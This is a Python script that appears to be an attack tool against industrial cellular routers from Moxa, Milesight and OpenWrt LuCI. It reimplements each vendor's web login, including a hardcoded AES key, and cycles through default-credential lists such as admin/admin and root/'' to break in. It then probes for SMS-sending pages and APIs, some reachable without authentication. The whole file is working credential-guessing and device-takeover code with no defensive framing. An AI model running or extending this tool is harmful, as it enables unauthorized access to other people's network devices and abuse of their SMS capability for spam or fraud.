#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Unified: LuCI + Moxa + BCS — detection + login + SMS"""

import base64, hashlib, json, re, time
from urllib.parse import urlparse
import requests

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

AES_KEY = b"1111111111111111"
AES_IV  = b"2222222222222222"

def _mk_session():
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"})
    return s

def login_moxa(base, session, user, pwd, timeout=4):
    try:
        session.get(f"{base}/Login.asp", timeout=timeout)
        ms = int(time.time() * 1000)
        r = session.get(f"{base}/webNonce", params={"user": user, "time": ms}, timeout=timeout)
        nonce = (r.text or "").strip()
        if not re.fullmatch(r"[0-9a-fA-F]{32}", nonce): return None
        sid = hashlib.md5((pwd + nonce).encode("latin-1")).hexdigest()
        host = urlparse(base).hostname
        if host: session.cookies.set("ssionID1", sid, path="/", domain=host)
        body = {"Username": user, "Password": "", "iw_interface": "web", "Submit.x": "42", "Submit.y": "15"}
        r = session.post(f"{base}/home.asp", data=body,
                        headers={"Referer": f"{base}/Login.asp", "Origin": base},
                        timeout=timeout, allow_redirects=True)
        if "toplogo" in (r.text or "") and "InputPassword" not in (r.text or ""):
            return "session_ok"
    except Exception: pass
    return None

def login_bcs(base, session, user, pwd, timeout=4):
    if not HAS_CRYPTO: return None
    try:
        cipher = AES.new(AES_KEY, AES.MODE_CBC, AES_IV)
        ct = cipher.encrypt(pad(pwd.encode("utf-8"), 16))
        enc = base64.b64encode(ct).decode()
    except Exception: return None
    payload = {"id": "1", "execute": 1, "core": "user", "function": "login",
               "values": [{"username": user, "password": enc}]}
    try:
        r = session.post(f"{base}/cgi", data=json.dumps(payload), timeout=timeout,
                        headers={"Content-Type": "application/x-www-form-urlencoded"})
        if r.status_code != 200: return None
        data = r.json()
        if data.get("status") in (0, "0"):
            msg = (str(data.get("message","")) + str(data.get("msg",""))).lower()
            if not any(w in msg for w in ("error","fail","denied","invalid")):
                return "session_ok"
    except Exception: pass
    return None

def login_luci(base, session, user, pwd, timeout=4):
    try:
        r = session.post(f"{base}/cgi-bin/luci",
                        data={"luci_username": user, "luci_password": pwd},
                        timeout=timeout, allow_redirects=False)
        for c in session.cookies:
            if "sysauth" in c.name.lower(): return c.value
        if r.status_code == 302 and "/admin" in (r.headers.get("Location","") or ""):
            return "session_ok"
    except Exception: pass
    return None

CRED_LISTS = {
    "moxa":     [
        ("admin", "moxa"),
        ("admin", ""),
        ("admin", "admin"),
    ],
    "milesight": [
        ("admin", "admin"),
        ("admin", ""),
        ("admin", "password"),
        ("admin", "milesight"),
    ],
    "luci": [
        ("admin", "admin"),
        ("admin", ""),
        ("admin", "password"),
        ("root", ""),
        ("root", "admin"),
        ("root", "password"),
        ("root", "root"),
    ],
}

def try_creds_auto(vendor_id, base, timeout=4):
    if vendor_id not in CRED_LISTS: return None
    sess = _mk_session()
    for user, pwd in CRED_LISTS[vendor_id]:
        if vendor_id == "moxa":
            if login_moxa(base, sess, user, pwd, timeout):
                return f"{user}/{pwd}", sess, "moxa"
        elif vendor_id == "milesight":
            if login_bcs(base, sess, user, pwd, timeout):
                return f"{user}/{pwd}", sess, "bcs"
        elif vendor_id == "luci":
            if login_luci(base, sess, user, pwd, timeout):
                return f"{user}/{pwd}", sess, "luci"
    return None


def check_sms_auto(vendor_id, base, timeout=4):
    """SMS capability check for all 3 vendors. Each uses its own logic.
    - Moxa: login (MD5) first, then check /manualSMS.asp
    - LuCI: check /cgi-bin/luci/admin/services/sms (works without auth often)
    - Milesight: yruo_sms query_outbox via /cgi (works without auth in many cases)
    """
    if vendor_id == "moxa":
        for user, pwd in CRED_LISTS["moxa"]:
            sess = _mk_session()
            if login_moxa(base, sess, user, pwd, timeout):
                try:
                    r = sess.get(f"{base}/manualSMS.asp", timeout=timeout)
                    if r.status_code == 200 and "InputPassword" not in (r.text or ""):
                        return "/manualSMS.asp"
                except Exception:
                    pass
                break
        return None

    elif vendor_id == "luci":
        sess = _mk_session()
        for path in [
            "/cgi-bin/luci/admin/services/sms",
            "/cgi-bin/luci/admin/modem/sms",
            "/cgi-bin/luci/admin/services/sms-tool",
        ]:
            try:
                r = sess.get(base + path, timeout=timeout)
                if r.status_code in (200, 401, 403):
                    if any(w in (r.text or "").lower() for w in ("sms", "message", "send")):
                        return path
            except Exception:
                pass
        return None

    elif vendor_id == "milesight":
        sess = _mk_session()
        try:
            payload = {
                "id": 99, "execute": 1,
                "core": "yruo_sms",
                "function": "query_outbox",
                "values": [{"base": "query_outbox", "limit": 1, "start": 0}],
            }
            r = sess.post(f"{base}/cgi", data=json.dumps(payload), timeout=timeout)
            if r.status_code == 200:
                body = (r.text or "").lower()
                if any(w in body for w in ("yruo_sms", "sms_", "outbox", "inbox")):
                    return "yruo_sms"
        except Exception:
            pass
        return None

    return None
